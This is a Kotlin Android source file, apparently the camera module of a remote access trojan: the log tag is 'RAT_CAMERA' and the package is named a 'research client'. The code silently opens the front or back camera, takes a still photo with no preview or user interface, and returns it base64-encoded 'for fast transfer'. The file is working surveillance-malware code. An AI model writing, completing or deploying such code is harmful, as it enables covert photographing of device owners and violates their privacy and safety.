package com.security.AndroidResearchClient.client.camera

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import android.util.Log
import androidx.core.content.ContextCompat
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

object CameraCapture {

    private const val TAG = "RAT_CAMERA"

    fun capture(context: Context, useFrontCamera: Boolean = false): String {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.CAMERA)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return "error: camera permission not granted"
        }

        val handlerThread = HandlerThread("CameraThread").apply { start() }
        val handler = Handler(handlerThread.looper)

        try {
            val cameraManager =
                context.getSystemService(Context.CAMERA_SERVICE) as CameraManager

            // Find camera based on facing direction
            val targetFacing = if (useFrontCamera)
                CameraCharacteristics.LENS_FACING_FRONT
            else
                CameraCharacteristics.LENS_FACING_BACK

            val cameraId = cameraManager.cameraIdList.firstOrNull { id ->
                val chars = cameraManager.getCameraCharacteristics(id)
                chars.get(CameraCharacteristics.LENS_FACING) == targetFacing
            } ?: cameraManager.cameraIdList.firstOrNull()
            ?: return "error: no camera found"

            val characteristics = cameraManager.getCameraCharacteristics(cameraId)
            val map = characteristics.get(
                CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP
            ) ?: return "error: no stream config"

            // Pick a reasonable size (<=1280px wide) for fast transfer
            val sizes = map.getOutputSizes(ImageFormat.JPEG)
            val targetSize = sizes.firstOrNull { it.width <= 1280 } ?: sizes.last()

            val imageReader = ImageReader.newInstance(
                targetSize.width, targetSize.height, ImageFormat.JPEG, 1
            )

            var imageBytes: ByteArray? = null
            val imageLatch = CountDownLatch(1)

            imageReader.setOnImageAvailableListener({ reader ->
                val image = reader.acquireLatestImage()
                if (image != null) {
                    val buffer = image.planes[0].buffer
                    imageBytes = ByteArray(buffer.remaining())
                    buffer.get(imageBytes!!)
                    image.close()
                }
                imageLatch.countDown()
            }, handler)

            // --- Open camera ---
            val cameraLatch = CountDownLatch(1)
            var cameraDevice: CameraDevice? = null

            cameraManager.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    cameraLatch.countDown()
                }

                override fun onDisconnected(camera: CameraDevice) {
                    camera.close()
                    cameraLatch.countDown()
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    Log.e(TAG, "Camera open error: $error")
                    camera.close()
                    cameraLatch.countDown()
                }
            }, handler)

            if (!cameraLatch.await(5, TimeUnit.SECONDS) || cameraDevice == null) {
                return "error: camera open timeout"
            }

            val camera = cameraDevice!!

            // --- Create capture session ---
            val sessionLatch = CountDownLatch(1)
            var session: CameraCaptureSession? = null

            @Suppress("DEPRECATION")
            camera.createCaptureSession(
                listOf(imageReader.surface),
                object : CameraCaptureSession.StateCallback() {
                    override fun onConfigured(s: CameraCaptureSession) {
                        session = s
                        sessionLatch.countDown()
                    }

                    override fun onConfigureFailed(s: CameraCaptureSession) {
                        Log.e(TAG, "Session config failed")
                        sessionLatch.countDown()
                    }
                },
                handler
            )

            if (!sessionLatch.await(5, TimeUnit.SECONDS) || session == null) {
                camera.close()
                return "error: session config timeout"
            }

            // --- Capture image ---
            val captureRequest = camera.createCaptureRequest(
                CameraDevice.TEMPLATE_STILL_CAPTURE
            ).apply {
                addTarget(imageReader.surface)
                set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO)
                set(CaptureRequest.JPEG_QUALITY, 70.toByte())
            }

            session!!.capture(captureRequest.build(), null, handler)

            if (!imageLatch.await(5, TimeUnit.SECONDS) || imageBytes == null) {
                session!!.close()
                camera.close()
                return "error: capture timeout"
            }

            session!!.close()
            camera.close()
            imageReader.close()

            Log.d(TAG, "Photo captured: ${imageBytes!!.size} bytes")
            return Base64.encodeToString(imageBytes, Base64.NO_WRAP)

        } catch (e: SecurityException) {
            return "error: security exception: ${e.message}"
        } catch (e: Exception) {
            Log.e(TAG, "Capture error", e)
            return "error: ${e.message}"
        } finally {
            handlerThread.quitSafely()
        }
    }
}
